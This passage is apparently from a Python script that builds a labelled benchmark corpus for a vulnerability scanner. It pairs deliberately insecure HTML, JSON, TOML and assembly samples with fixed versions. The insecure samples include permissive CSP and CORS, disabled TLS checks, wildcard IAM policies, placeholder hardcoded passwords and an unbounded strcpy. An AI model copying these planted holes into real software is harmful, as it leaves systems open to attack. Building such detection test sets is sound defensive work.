            "html", f"html_xss_{i:02d}_fp", "html",
            f"""<!DOCTYPE html>
<html lang="en">
<head><title>{d['svc']} portal</title></head>
<body>
  <a href="/{d['svc']}/dashboard">Open {d['svc']}</a>
  <img src="/static/{d['svc']}.png" alt="{d['svc']} icon">
</body>
</html>
""",
            False, "CWE-79", "xss", f"HTML safe relative href and static img ({d['svc']})",
        )

        # 2. Reverse Tabnabbing target="_blank" without rel="noopener noreferrer" (CWE-1022 / misconfig)
        b.add(
            "html", f"html_tabnab_{i:02d}_tp", "html",
            f"""<!DOCTYPE html>
<html lang="en">
<body>
  <a href="https://partner.example/{d['svc']}/{i}" target="_blank">Partner {d['svc']}</a>
</body>
</html>
""",
            True, "CWE-1022", "misconfig", f"HTML target=_blank without rel=noopener ({d['svc']})",
        )
        b.add(
            "html", f"html_tabnab_{i:02d}_fp", "html",
            f"""<!DOCTYPE html>
<html lang="en">
<body>
  <a href="https://partner.example/{d['svc']}/{i}" target="_blank" rel="noopener noreferrer">Partner {d['svc']}</a>
</body>
</html>
""",
            False, "CWE-1022", "misconfig", f"HTML target=_blank with rel=noopener noreferrer ({d['svc']})",
        )

        # 3. Missing Subresource Integrity (SRI) on external CDN script (CWE-353 / misconfig)
        b.add(
            "html", f"html_sri_{i:02d}_tp", "html",
            f"""<!DOCTYPE html>
<html lang="en">
<head>
  <script src="https://cdn.example.net/libs/{d['svc']}-{i}.min.js"></script>
</head>
<body><main id="{d['svc']}"></main></body>
</html>
""",
            True, "CWE-353", "misconfig", f"HTML external script without SRI integrity attribute ({d['svc']})",
        )
        b.add(
            "html", f"html_sri_{i:02d}_fp", "html",
            f"""<!DOCTYPE html>
<html lang="en">
<head>
  <script src="https://cdn.example.net/libs/{d['svc']}-{i}.min.js" integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC" crossorigin="anonymous"></script>
</head>
<body><main id="{d['svc']}"></main></body>
</html>
""",
            False, "CWE-353", "misconfig", f"HTML external script verified with SHA-384 SRI ({d['svc']})",
        )

        # 4. Permissive CSP unsafe-inline/unsafe-eval (CWE-693 / misconfig)
        b.add(
            "html", f"html_csp_{i:02d}_tp", "html",
            f"""<!DOCTYPE html>
<html lang="en">
<head>
  <meta http-equiv="Content-Security-Policy" content="default-src * 'unsafe-inline' 'unsafe-eval'">
</head>
<body><p>{d['svc']} page {i}</p></body>
</html>
""",
            True, "CWE-693", "misconfig", f"HTML unsafe-inline/unsafe-eval wildcard CSP ({d['svc']})",
        )
        b.add(
            "html", f"html_csp_{i:02d}_fp", "html",
            f"""<!DOCTYPE html>
<html lang="en">
<head>
  <meta http-equiv="Content-Security-Policy" content="default-src 'self'; object-src 'none'; base-uri 'self'">
</head>
<body><p>{d['svc']} page {i}</p></body>
</html>
""",
            False, "CWE-693", "misconfig", f"HTML strict self-only CSP ({d['svc']})",
        )


# ---------------------------------------------------------------------------
# 13. JSON (80 cases: 4 families x 10 variants x TP/FP)
# ---------------------------------------------------------------------------
def gen_json(b: CorpusBuilder) -> None:
    for i, d in enumerate(DOMAINS, 1):
        # 1. Hardcoded secret / DB & API password (CWE-798)
        b.add(
            "json", f"json_secret_{i:02d}_tp", "json",
            json.dumps(
                {
                    "service": d["svc"],
                    "db_username": f"admin_{d['svc']}",
                    "db_password": f"HardcodedProdDbPass_{d['svc']}_{i:02d}!",
                    "jwt_signing_secret": f"HardcodedJwtSigningSecret_{d['svc']}_{i:02d}_99887766",
                },
                indent=2,
            ),
            True, "CWE-798", "secrets", f"JSON hardcoded DB password and JWT signing secret ({d['svc']})",
        )
        b.add(
            "json", f"json_secret_{i:02d}_fp", "json",
            json.dumps(
                {
                    "service": d["svc"],
                    "aws_access_key_id_env": f"{d['svc'].upper()}_AWS_KEY_ID",
                    "aws_secret_access_key_env": f"{d['svc'].upper()}_AWS_SECRET",
                    "vault_path": f"secret/data/{d['svc']}/prod",
                },
                indent=2,
            ),
            False, "CWE-798", "secrets", f"JSON vault/env secret references ({d['svc']})",
        )

        # 2. Wildcard IAM policy (CWE-269 / misconfig)
        b.add(
            "json", f"json_iam_{i:02d}_tp", "json",
            json.dumps(
                {
                    "Version": "2012-10-17",
                    "Statement": [
                        {
                            "Sid": f"AllowAll{d['svc'].capitalize()}{i}",
                            "Effect": "Allow",
                            "Action": "*",
                            "Resource": "*",
                        }
                    ],
                },
                indent=2,
            ),
            True, "CWE-269", "misconfig", f"JSON wildcard IAM policy Action:* Resource:* ({d['svc']})",
        )
        b.add(
            "json", f"json_iam_{i:02d}_fp", "json",
            json.dumps(
                {
                    "Version": "2012-10-17",
                    "Statement": [
                        {
                            "Sid": f"ReadOnly{d['svc'].capitalize()}{i}",
                            "Effect": "Allow",
                            "Action": ["s3:GetObject"],
                            "Resource": [f"arn:aws:s3:::{d['bucket']}-{i}/*"],
                        }
                    ],
                },
                indent=2,
            ),
            False, "CWE-269", "misconfig", f"JSON least-privilege IAM policy ({d['svc']})",
        )

        # 3. Permissive CORS with credentials (CWE-942 / misconfig)
        b.add(
            "json", f"json_cors_{i:02d}_tp", "json",
            json.dumps(
                {
                    "service": d["svc"],
                    "cors": {
                        "allow_origin": "*",
                        "allow_credentials": True,
                        "allow_methods": ["GET", "POST", "PUT", "DELETE"],
                    },
                },
                indent=2,
            ),
            True, "CWE-942", "misconfig", f"JSON wildcard CORS origin with allow_credentials=true ({d['svc']})",
        )
        b.add(
            "json", f"json_cors_{i:02d}_fp", "json",
            json.dumps(
                {
                    "service": d["svc"],
                    "cors": {
                        "allow_origin": f"https://{d['host']}",
                        "allow_credentials": True,
                        "allow_methods": ["GET", "POST"],
                    },
                },
                indent=2,
            ),
            False, "CWE-942", "misconfig", f"JSON origin-pinned CORS configuration ({d['svc']})",
        )

        # 4. Insecure TLS / privileged runtime config (CWE-295 / crypto)
        b.add(
            "json", f"json_tls_{i:02d}_tp", "json",
            json.dumps(
                {
                    "service": d["svc"],
                    "upstream": f"https://{d['host']}",
                    "tls": {
                        "rejectUnauthorized": False,
                        "minVersion": "TLSv1.0",
                    },
                },
                indent=2,
            ),
            True, "CWE-295", "crypto", f"JSON rejectUnauthorized=false and TLSv1.0 ({d['svc']})",
        )
        b.add(
            "json", f"json_tls_{i:02d}_fp", "json",
            json.dumps(
                {
                    "service": d["svc"],
                    "upstream": f"https://{d['host']}",
                    "tls": {
                        "rejectUnauthorized": True,
                        "minVersion": "TLSv1.3",
                    },
                },
                indent=2,
            ),
            False, "CWE-295", "crypto", f"JSON strict TLS 1.3 verification ({d['svc']})",
        )


# ---------------------------------------------------------------------------
# 14. TOML (80 cases: 4 families x 10 variants x TP/FP)
# ---------------------------------------------------------------------------
def gen_toml(b: CorpusBuilder) -> None:
    for i, d in enumerate(DOMAINS, 1):
        # 1. Hardcoded secret / DB password (CWE-798)
        b.add(
            "toml", f"toml_secret_{i:02d}_tp", "toml",
            f"""[service]
name = "{d['svc']}"
host = "{d['host']}"

[database]
url = "postgres://admin:ProdPass_{d['svc']}_{i:02d}!@{d['host']}:5432/{d['table']}"
api_secret = "HardcodedTomlApiSecret_{d['svc']}_{i:02d}_99887766"
""",
            True, "CWE-798", "secrets", f"TOML hardcoded database password and API secret ({d['svc']})",
        )
        b.add(
            "toml", f"toml_secret_{i:02d}_fp", "toml",
            f"""[service]
name = "{d['svc']}"
host = "{d['host']}"

[database]
host = "{d['host']}"
port = 5432
name = "{d['table']}"
password_env = "{d['svc'].upper()}_DB_PASSWORD"
""",
            False, "CWE-798", "secrets", f"TOML environment variable secret reference ({d['svc']})",
        )

        # 2. Insecure TLS disabled (CWE-295)
        b.add(
            "toml", f"toml_tls_{i:02d}_tp", "toml",
            f"""[client.{d['svc']}]
endpoint = "https://{d['host']}"
verify_tls = false
insecure_skip_verify = true
min_tls_version = "1.0"
""",
            True, "CWE-295", "crypto", f"TOML TLS verification disabled ({d['svc']})",
        )
        b.add(
            "toml", f"toml_tls_{i:02d}_fp", "toml",
            f"""[client.{d['svc']}]
endpoint = "https://{d['host']}"
verify_tls = true
insecure_skip_verify = false
min_tls_version = "1.3"
""",
            False, "CWE-295", "crypto", f"TOML strict TLS 1.3 verification ({d['svc']})",
        )

        # 3. Insecure cookie flags (CWE-614 / securecookie)
        b.add(
            "toml", f"toml_cookie_{i:02d}_tp", "toml",
            f"""[session.{d['svc']}]
cookie_name = "{d['svc']}_sid"
http_only = false
secure = false
same_site = "None"
""",
            True, "CWE-614", "securecookie", f"TOML insecure session cookie settings ({d['svc']})",
        )
        b.add(
            "toml", f"toml_cookie_{i:02d}_fp", "toml",
            f"""[session.{d['svc']}]
cookie_name = "{d['svc']}_sid"
http_only = true
secure = true
same_site = "Strict"
""",
            False, "CWE-614", "securecookie", f"TOML hardened HttpOnly+Secure+Strict cookie ({d['svc']})",
        )

        # 4. Anonymous / debug admin exposure (CWE-284 / misconfig)
        b.add(
            "toml", f"toml_auth_{i:02d}_tp", "toml",
            f"""[admin.{d['svc']}]
bind_addr = "0.0.0.0:9000"
allow_anonymous = true
debug_endpoints = true
""",
            True, "CWE-284", "misconfig", f"TOML public 0.0.0.0 admin with anonymous access ({d['svc']})",
        )
        b.add(
            "toml", f"toml_auth_{i:02d}_fp", "toml",
            f"""[admin.{d['svc']}]
bind_addr = "127.0.0.1:9000"
allow_anonymous = false
debug_endpoints = false
""",
            False, "CWE-284", "misconfig", f"TOML loopback-only authenticated admin ({d['svc']})",
        )


# ---------------------------------------------------------------------------
# 15. Assembly / GAS x86_64 & AArch64 (60 cases: 3 families x 10 variants x TP/FP)
# ---------------------------------------------------------------------------
def gen_asm(b: CorpusBuilder) -> None:
    for i, d in enumerate(DOMAINS, 1):
        # 1. Executable stack GNU-stack marker (CWE-693 / misconfig)
        b.add(
            "asm", f"asm_execstack_{i:02d}_tp", "S",
            f"""/* {d['svc']} assembly routine with executable stack */
.text
.globl {d['svc']}_copy_{i}
{d['svc']}_copy_{i}:
    mov %rdi, %rax
    ret
.section .note.GNU-stack,"x",@progbits
""",
            True, "CWE-693", "misconfig", f"GAS assembly requesting executable stack ({d['svc']})",
        )
        b.add(
            "asm", f"asm_execstack_{i:02d}_fp", "S",
            f"""/* {d['svc']} assembly routine with non-executable stack */
.text
.globl {d['svc']}_copy_{i}_safe
{d['svc']}_copy_{i}_safe:
    mov %rdi, %rax
    ret
.section .note.GNU-stack,"",@progbits
""",
            False, "CWE-693", "misconfig", f"GAS assembly enforcing non-executable stack ({d['svc']})",
        )

        # 2. Unsafe unbounded gets/strcpy call in assembly (CWE-120 / memory)
        b.add(
            "asm", f"asm_gets_{i:02d}_tp", "S",
            f"""/* {d['svc']} calls unbounded strcpy into fixed stack buffer */
.text
.globl {d['svc']}_load_{i}
{d['svc']}_load_{i}:
    push %rbp
    mov %rsp, %rbp
    sub $64, %rsp
    mov %rdi, %rsi
    lea -64(%rbp), %rdi
    call strcpy
    leave
    ret
.section .note.GNU-stack,"",@progbits
""",
            True, "CWE-120", "memory", f"GAS x86_64 unbounded strcpy into 64-byte stack frame ({d['svc']})",
        )
        b.add(
            "asm", f"asm_gets_{i:02d}_fp", "S",
            f"""/* {d['svc']} calls bounded strncpy with explicit length cap */
.text
.globl {d['svc']}_load_{i}_safe
{d['svc']}_load_{i}_safe:
    push %rbp
    mov %rsp, %rbp
    sub $64, %rsp
    mov %rdi, %rsi
    lea -64(%rbp), %rdi
    mov $63, %edx
    call strncpy
    movb $0, -1(%rbp)
    leave
    ret
.section .note.GNU-stack,"",@progbits
""",
            False, "CWE-120", "memory", f"GAS x86_64 bounded strncpy with null termination ({d['svc']})",
        )

        # 3. Hardcoded cleartext secret in .rodata (CWE-798)
        b.add(
            "asm", f"asm_secret_{i:02d}_tp", "S",
            f"""/* {d['svc']} embeds cleartext API password directly in .rodata */
.section .rodata
.globl {d['svc']}_secret_{i}
{d['svc']}_secret_{i}:
    .asciz "HardcodedAsmProdPassword_{d['svc']}_{i:02d}!"
.text
.globl get_{d['svc']}_key_{i}
get_{d['svc']}_key_{i}:
    lea {d['svc']}_secret_{i}(%rip), %rax
    ret
.section .note.GNU-stack,"",@progbits
""",
            True, "CWE-798", "secrets", f"GAS assembly hardcoded cleartext password in .rodata ({d['svc']})",
        )
        b.add(
            "asm", f"asm_secret_{i:02d}_fp", "S",
            f"""/* {d['svc']} loads key name from environment via getenv */
.section .rodata
.Lenv_name_{i}:
    .asciz "{d['svc'].upper()}_API_KEY"
.text
.globl get_{d['svc']}_key_{i}_safe
get_{d['svc']}_key_{i}_safe:
    lea .Lenv_name_{i}(%rip), %rdi
    jmp getenv
.section .note.GNU-stack,"",@progbits
""",
            False, "CWE-798", "secrets", f"GAS assembly reading key via getenv ({d['svc']})",
        )


def main() -> None:
    if OUT_DIR.exists():
        shutil.rmtree(OUT_DIR)
    OUT_DIR.mkdir(parents=True, exist_ok=True)

    b = CorpusBuilder()
    gen_typescript(b)
    gen_javascript(b)
    gen_go(b)
    gen_rust(b)
    gen_cpp(b)
    gen_csharp(b)
    gen_php(b)
    gen_php_only(b)
    gen_bash(b)
    gen_hcl(b)
    gen_sql(b)
    gen_html(b)
    gen_json(b)
    gen_toml(b)
    gen_asm(b)

    manifest = {
        "schema_version": 1,
        "corpus": "ironoak_polyglot",
        "license": "MIT",
        "total_cases": len(b.cases),
        "cases": b.cases,
    }
    (OUT_DIR / "manifest.json").write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")

    by_lang: dict[str, list[dict[str, Any]]] = {}
    for c in b.cases:
        by_lang.setdefault(c["language"], []).append(c)
    print(f"Generated {len(b.cases)} cases across {len(by_lang)} languages in {OUT_DIR}:")
    for lang, items in sorted(by_lang.items()):
        tp = sum(1 for x in items if x["expected_vulnerable"])
        fp = len(items) - tp
        print(f"  {lang:12s}: {len(items):4d} ({tp} vuln, {fp} safe)")


if __name__ == "__main__":
    main()
